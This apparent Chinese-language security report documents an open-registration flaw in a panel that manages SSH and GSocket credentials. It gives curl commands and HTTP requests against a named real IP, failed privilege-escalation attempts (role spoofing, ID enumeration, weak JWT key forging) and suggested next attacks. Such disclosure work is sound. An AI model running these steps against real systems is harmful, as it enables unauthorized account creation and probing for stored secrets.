# Hugo Dashboard（GSocket/SSH 凭据管理面板）— 注册门禁绕过 / 开放注册

## 1. 资产指纹

- 面板用于管理 SSH / GSocket / GGSocket 连接，每条连接含 command、secretKey、sessionPassword
- 连接详情接口：`GET /api/connections/{id}/reveal`
- 设置项含 Telegram `botToken`（`GET /api/settings/telegram`，返回 masked）
- 前端路由用 localStorage 键 `hugo_register_unlocked` 控制注册页是否可见 —— **纯客户端门禁**
- 后端：`POST /api/auth/register`，JSON，返回 JWT（HS256）

## 2. 复现步骤

### 2.1 前置

- 能直连面板 443（本例 `18.140.160.87`），请求带 `Host: <panel-domain>`
- 不需要任何既有账号 / 邀请码 / 会话
- 本机有全局代理时用 `--noproxy '*'`，否则出口变化可能 403

### 2.2 前端门禁确认

```bash
curl -sk --noproxy '*' https://<IP>/ -H 'Host: <panel-domain>' -o home.html
grep -oiE 'hugo_register_unlocked|localStorage[^;]{0,60}' home.html | head
```

命中即说明"注册受限"只是浏览器里的开关，不代表服务端有校验（但必须再用实际 POST 证明）。

### 2.3 基线对照（证明存在参数校验，但无资格校验）

```bash
curl -sk --noproxy '*' -i -X POST https://<IP>/api/auth/register \
  -H 'Host: <panel-domain>' -H 'Content-Type: application/json' --data '{}'
# 期望 400 / 422
```

### 2.4 主请求

```http
POST /api/auth/register HTTP/1.1
Host: <panel-domain>
Content-Type: application/json

{"email":"attacker-test@protonmail.com","password":"<A_STRONG_TEST_PW>"}
```

```http
HTTP/1.1 201 Created

{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...","user":{"id":19,"email":"attacker-test@protonmail.com"}}
```

判据：

- `201 Created` + 可用 JWT + `user.id` 自增（本次实测 id=18、19）
- 同邮箱重复注册报冲突，换邮箱即成功 → 无限制开号，而非预置某个账号
- 无验证码、无邀请码、无邮箱域名白名单

### 2.5 权限边界（必做）

```bash
TOKEN='<token>'
curl -sk --noproxy '*' https://<IP>/api/settings/telegram -H 'Host: <panel-domain>' -H "Authorization: Bearer $TOKEN"
# {"canManage":true,"enabled":false,"isAdmin":false,"scope":"own-connections","botTokenMasked":""}

curl -sk --noproxy '*' https://<IP>/api/connections -H 'Host: <panel-domain>' -H "Authorization: Bearer $TOKEN"
# {"connections":[]}

for i in $(seq 1 17); do
  printf '%s ' "$i"
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
    https://<IP>/api/connections/$i/reveal -H 'Host: <panel-domain>' -H "Authorization: Bearer $TOKEN"
done
# 1..17 全 404 {"error":"Not found"}
```

结论：新账号被锁定在 `scope=own-connections`、`isAdmin=false`，`connections` 为空；`/reveal` 对他人连接全部 404，**不是 IDOR**。

### 2.6 已排除的提权路线（别重复踩）

| 尝试 | 结果 |
|---|---|
| 注册/注册后请求体伪造 `role: "admin"` / `isAdmin: true` | 无效，回读仍 `isAdmin:false` |
| `GET /api/connections/{1..17}/reveal` | 全部 404，服务端按 owner 过滤 |
| JWT HS256 常见弱密钥离线尝试（35 个候选） | 均不匹配 |
| 用弱密钥重签 `sub=1` 伪造管理员 | 不匹配签名，未成功 |

## 3. 定级依据

- 成立部分：注册接口无任何资格校验，任意人可无限创建账号并取得 JWT（CWE-620 / 认证缺陷）
- 未成立部分：无法读取其他运营者的连接、密钥、botToken
- 因此 severity = low；但该面板存放 SSH 连接与密钥，注册面开放属于高危信号，应在报告中单独标注"价值面 vs 已证影响"的区别

## 4. 后续可试方向

1. `/api/connections` 的 create / import 是否接受显式 `ownerId` 或 `teamId`（批量赋值）
2. `/api/settings/*` 是否有写操作只校验 `canManage` 而不校验 admin
3. `/api/servers`、GSocket 上游配置、用户枚举（注册冲突 + 密码重置消息差异）
4. 前端 bundle 里是否有硬编码 token / 默认管理员口令
